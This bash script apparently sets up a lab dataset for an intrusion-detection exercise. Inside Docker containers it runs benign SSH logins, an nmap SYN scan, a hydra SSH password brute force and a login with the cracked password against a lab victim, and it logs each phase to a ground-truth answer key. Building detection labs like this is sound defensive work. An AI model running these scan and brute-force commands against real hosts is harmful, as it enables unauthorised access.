#!/bin/bash
# Run from ~/pyhunter-lab. Writes the answer key to captures/ground_truth.txt
GT=captures/ground_truth.txt
VICTIM=172.20.0.10
: > "$GT"
mark() { echo "$(date -u +%FT%TZ) $*" | tee -a "$GT"; }
atk() { docker exec attacker "$@"; }

mark "PHASE=benign_start"
for i in 1 2 3; do
  atk sshpass -p sunshine1 ssh -o StrictHostKeyChecking=no alice@$VICTIM 'whoami' >/dev/null
  sleep 2
done
mark "BENIGN: 3 legitimate logins by alice (success)"
for i in 1 2; do
  atk sshpass -p wrongpass ssh -o StrictHostKeyChecking=no alice@$VICTIM 'true' >/dev/null 2>&1
done
mark "BENIGN: 2 mistyped-password failures by alice (below any sane threshold)"
atk ping -c 3 $VICTIM >/dev/null
mark "PHASE=benign_end"
sleep 20

mark "PHASE=recon tool=nmap -sS -p 1-1000 src=172.20.0.20 dst=$VICTIM"
atk nmap -sS -p 1-1000 $VICTIM >/dev/null
mark "PHASE=recon_end"
sleep 20

mark "PHASE=bruteforce tool=hydra user=alice -t 4 src=172.20.0.20"
atk hydra -l alice -P /root/passwords.txt -t 4 ssh://$VICTIM
mark "PHASE=bruteforce_end"
sleep 5

mark "PHASE=access method=ssh user=alice password=sunshine1"
atk sshpass -p sunshine1 ssh -o StrictHostKeyChecking=no alice@$VICTIM 'id; whoami'
mark "PHASE=access_end"
